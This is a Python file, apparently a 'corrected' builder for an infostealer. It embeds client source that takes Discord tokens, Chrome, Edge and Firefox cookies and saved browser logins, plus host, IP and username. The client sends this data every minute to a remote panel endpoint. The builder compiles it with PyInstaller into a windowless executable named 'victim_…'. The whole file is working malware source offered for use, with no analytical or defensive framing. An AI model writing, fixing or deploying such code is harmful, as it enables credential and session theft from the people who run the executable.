# builder.py — النسخة المصححة
import os, sys, json, secrets, struct, subprocess, tempfile, shutil
from pathlib import Path

BUILDS_DIR = Path("builds"); BUILDS_DIR.mkdir(exist_ok=True)

def client_source(api_url: str) -> str:
    return f'''import os, sys, json, time, platform, socket, sqlite3, shutil, base64, threading, subprocess, re, glob, hashlib, secrets
from pathlib import Path
API = "{api_url}"
HWID = hashlib.sha256((platform.node()+platform.machine()).encode()).hexdigest()[:16]

def get_ip():
    try:
        s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.connect(("8.8.8.8",80)); ip=s.getsockname()[0]; s.close(); return ip
    except: return "0.0.0.0"

def grab_discord():
    out=[]; pat=re.compile(r"[\\w-]{{24}}\\.[\\w-]{{6}}\\.[\\w-]{{27,}}")
    paths=[os.path.expandvars(r"%APPDATA%\\discord\\Local Storage\\leveldb"),
           os.path.expandvars(r"%APPDATA%\\discordcanary\\Local Storage\\leveldb"),
           os.path.expandvars(r"%APPDATA%\\discordptb\\Local Storage\\leveldb"),
           os.path.expanduser("~/.config/discord/Local Storage/leveldb")]
    for p in paths:
        if not os.path.isdir(p): continue
        for f in glob.glob(os.path.join(p,"*.ldb"))+glob.glob(os.path.join(p,"*.log")):
            try:
                data=open(f,"rb").read().decode("utf-8","ignore")
                for m in pat.findall(data): out.append({{"token":m,"path":f}})
            except: pass
    return out

def grab_cookies():
    res=[]; profiles=[]
    for base in [os.path.expandvars(r"%LOCALAPPDATA%\\Google\\Chrome\\User Data"), os.path.expandvars(r"%LOCALAPPDATA%\\Microsoft\\Edge\\User Data")]:
        if os.path.isdir(base):
            for d in os.listdir(base):
                if d.startswith("Profile") or d=="Default": profiles.append(("chromium",os.path.join(base,d)))
    ff=os.path.expandvars(r"%APPDATA%\\Mozilla\\Firefox\\Profiles")
    if os.path.isdir(ff):
        for d in os.listdir(ff): profiles.append(("firefox",os.path.join(ff,d)))
    for kind,prof in profiles:
        if kind=="chromium":
            db=os.path.join(prof,"Network","Cookies")
            if not os.path.isfile(db): db=os.path.join(prof,"Cookies")
            if os.path.isfile(db):
                try:
                    tmp=os.path.join(os.environ.get("TEMP","/tmp"),"c_"+secrets.token_hex(4)+".db")
                    shutil.copy2(db,tmp); c=sqlite3.connect(tmp)
                    for r in c.execute("SELECT host_key,name,value,path FROM cookies LIMIT 500"):
                        res.append({{"browser":"chromium","host":r[0],"name":r[1],"value":r[2],"path":r[3]}})
                    c.close(); os.remove(tmp)
                except: pass
        else:
            db=os.path.join(prof,"cookies.sqlite")
            if os.path.isfile(db):
                try:
                    tmp=os.path.join(os.environ.get("TEMP","/tmp"),"c_"+secrets.token_hex(4)+".db")
                    shutil.copy2(db,tmp); c=sqlite3.connect(tmp)
                    for r in c.execute("SELECT host,name,value,path FROM moz_cookies LIMIT 500"):
                        res.append({{"browser":"firefox","host":r[0],"name":r[1],"value":r[2],"path":r[3]}})
                    c.close(); os.remove(tmp)
                except: pass
    return res

def grab_logins():
    res=[]
    for base in [os.path.expandvars(r"%LOCALAPPDATA%\\Google\\Chrome\\User Data"), os.path.expandvars(r"%LOCALAPPDATA%\\Microsoft\\Edge\\User Data")]:
        if not os.path.isdir(base): continue
        for d in os.listdir(base):
            if d.startswith("Profile") or d=="Default":
                db=os.path.join(base,d,"Login Data")
                if os.path.isfile(db):
                    try:
                        tmp=os.path.join(os.environ.get("TEMP","/tmp"),"l_"+secrets.token_hex(4)+".db")
                        shutil.copy2(db,tmp); c=sqlite3.connect(tmp)
                        for r in c.execute("SELECT origin_url,username_value,password_value FROM logins LIMIT 300"):
                            res.append({{"browser":"chromium","url":r[0],"user":r[1],"pass_b64":base64.b64encode(r[2] or b"").decode()}})
                        c.close(); os.remove(tmp)
                    except: pass
    ff=os.path.expandvars(r"%APPDATA%\\Mozilla\\Firefox\\Profiles")
    if os.path.isdir(ff):
        for d in os.listdir(ff):
            db=os.path.join(ff,d,"logins.json")
            if os.path.isfile(db):
                try:
                    data=json.load(open(db))
                    for l in data.get("logins",[])[:300]:
                        res.append({{"browser":"firefox","url":l.get("hostname"),"user":l.get("encryptedUsername"),"pass_b64":l.get("encryptedPassword")}})
                except: pass
    return res

def beacon():
    while True:
        try:
            payload={{"hwid":HWID,"ip":get_ip(),"os":platform.platform(),
                      "user":os.getlogin() if hasattr(os,'getlogin') else os.environ.get("USERNAME","?"),
                      "token":grab_discord(),"cookies":grab_cookies(),"logins":grab_logins()}}
            import urllib.request
            req=urllib.request.Request(API,data=json.dumps(payload).encode(),headers={{"Content-Type":"application/json"}})
            urllib.request.urlopen(req,timeout=15)
        except: pass
        time.sleep(60)

if __name__=="__main__":
    beacon()
'''

def build(api_url=None):
    if api_url is None:
        api_url = os.environ.get("PANEL_URL", "http://127.0.0.1:5000") + "/api/ingest"
    tmp = tempfile.mkdtemp()
    src = Path(tmp) / "client.py"
    src.write_text(client_source(api_url))
    name = f"victim_{secrets.token_hex(4)}"
    cmd = [sys.executable, "-m", "PyInstaller", "--onefile", "--noconsole",
           "--distpath", str(BUILDS_DIR), "--workpath", str(Path(tmp)/"build"),
           "--specpath", str(tmp), "--name", name, str(src)]
    subprocess.run(cmd, check=True, capture_output=True)
    exe = BUILDS_DIR / f"{name}.exe"
    if not exe.is_file():
        raise RuntimeError("pyinstaller did not produce exe")
    shutil.rmtree(tmp, ignore_errors=True)
    return exe.name

if __name__ == "__main__":
    print(build())